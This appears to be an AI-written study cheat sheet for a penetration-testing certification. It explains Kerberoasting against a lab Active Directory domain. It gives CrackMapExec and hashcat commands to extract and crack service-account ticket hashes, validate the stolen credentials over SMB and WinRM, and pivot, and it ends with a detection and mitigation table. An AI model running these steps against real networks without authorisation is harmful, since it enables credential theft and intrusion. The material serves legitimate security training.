
---

### 📋 Part 2: The Cheat Sheet

`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "Kerberos"
  - "Kerberoasting"
date: "2026-09-04"
status: complete
difficulty: intermediate
---

# Kerberoasting with CrackMapExec & Hashcat

> **🎯 Objective:** Request, extract, and crack Ticket Granting Service (TGS) tickets for Active Directory service accounts (SPNs) to obtain plaintext credentials.

---

## 📋 Overview

Kerberoasting targets Active Directory accounts configured with a Service Principal Name (SPN). Any authenticated domain user can request a TGS ticket for these accounts. The ticket contains a portion encrypted with the service account's NTLM hash, allowing attackers to extract the hash and crack it offline to reveal the plaintext password.

**Key Concepts:**
- Service Principal Names (SPN)
- TGS Ticket Extraction (Authenticated Attack)
- Hashcat Module 13100
- Metadata Extraction (Group Memberships, Last Logon)

---

## 🔍 Phase 1: Discovery & Execution

### Prerequisite: Ensure FQDN Resolution
*LDAP attacks in CME require the domain name. Ensure the DC's FQDN is in `/etc/hosts`.*
```bash
echo "10.129.204.177 inlanefreight.htb dc01.inlanefreight.htb" | sudo tee -a /etc/hosts
```

### Requesting Kerberoastable Hashes
```bash
# Use valid domain credentials to request TGS tickets for all accounts with an SPN
crackmapexec ldap dc01.inlanefreight.htb -u grace -p 'Inlanefreight01!' --kerberoasting kerberoasting.out
```

> [!TIP] Ignore the CCache Warning
> You will see `CRITICAL:impacket:CCache file is not found. Skipping...`. This is normal when authenticating via NTLM (`-u`/`-p`) instead of a Kerberos ticket. The hashes are still successfully extracted.

---

## 💥 Phase 2: Exploitation (Offline Cracking)

Once you have the `kerberoasting.out` file containing `$krb5tgs$23$*...` hashes, use Hashcat to crack them offline.

### Hashcat Execution
```bash
# -m 13100: Kerberos 5, etype 23, TGS-REP
hashcat -m 13100 kerberoasting.out /usr/share/wordlists/rockyou.txt
```

### Viewing Cracked Passwords
```bash
hashcat -m 13100 kerberoasting.out /usr/share/wordlists/rockyou.txt --show
```

---

## ⚔️ Phase 3: Validation & Post-Exploitation

After cracking a password (e.g., `peter:Password123`), you must verify if the account is still active and usable.

### Step 1: Validate Credentials via SMB
```bash
crackmapexec smb <TARGET_IP> -u peter -p 'Password123'
```

### Step 2: Leverage Extracted Metadata
Review the CME output from Phase 1. It includes valuable intel:
- **`memberOf`**: Tells you the account's group memberships (e.g., `Remote Management Users` implies WinRM access).
- **`pwdLastSet` / `lastLogon`**: Helps identify if the account is actively used or dormant.

### Step 3: Pivot with New Credentials
If validated, use the new credentials to enumerate further, check for WinRM access, or search for sensitive data in SMB shares.
```bash
# Check if the cracked account has WinRM access
crackmapexec winrm <TARGET_IP> -u peter -p 'Password123'

# Check accessible SMB shares
crackmapexec smb <TARGET_IP> -u peter -p 'Password123' --shares
```

---

## 🗺️ Exam Mental Model

```text
Obtain Initial Foothold -> Request TGS Tickets (CME --kerberoasting) -> Extract $krb5tgs$23$ Hashes -> Crack Offline (Hashcat -m 13100) -> Validate Creds (SMB) -> Review Metadata (memberOf) -> Pivot to New Access.
```

> [!SUCCESS] Kerberoasting Rule of Thumb
> Kerberoasting is an **authenticated** attack. You must have at least one valid domain account to request the tickets. Unlike ASREPRoasting (Hashcat `-m 18200`), Kerberoasting uses Hashcat module **`-m 13100`**.

---

## 🛡️ Defensive Perspective

| Misconfiguration | Detection | Mitigation |
|---|---|---|
| Weak Service Account Passwords | Event ID 4769 (TGS requested) with weak encryption types (RC4). | Enforce long, complex passwords (25+ chars) for all service accounts. |
| SPN Mismanagement | Audit of accounts with SPNs assigned to regular user objects. | Use Group Managed Service Accounts (gMSA) which automatically manage 240-character randomized passwords. |
| Offline Hash Cracking | N/A (Happens outside the network) | Implement Tiered Administration and restrict service accounts from logging in interactively. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Kerberoasting targets accounts with a **Service Principal Name (SPN)**.
> 2. It is an **authenticated** attack; you need valid domain credentials to request the tickets.
> 3. The Hashcat module for TGS-REP hashes is **`-m 13100`** (unlike AS-REP which is `-m 18200`).
> 4. CME outputs valuable metadata alongside the hash, including `memberOf` and `lastLogon`.
> 5. Always validate cracked credentials via SMB before attempting to use them for lateral movement.

---

## 🔗 Related Topics

- [[ASREPRoasting: TGT Hash Extraction]]
- [[Active Directory: Service Principal Names (SPN)]]
- [[Hashcat: Common Cheatsheet & Modules]]
- [[Post-Exploitation: WinRM & PowerShell Remoting]]

---

## 🧪 Practice

- [ ] Add the target DC's FQDN to your `/etc/hosts` file.
- [ ] Run a Kerberoasting attack using valid domain credentials and save the output to a file.
- [ ] Successfully crack an extracted `$krb5tgs$23$*...` hash using Hashcat `-m 13100`.
- [ ] Review the metadata output to identify the cracked account's group memberships.
```

Let me know when you are ready to move on to the next section (searching shared folders), or if you have any questions about the differences between Kerberoasting and ASREPRoasting!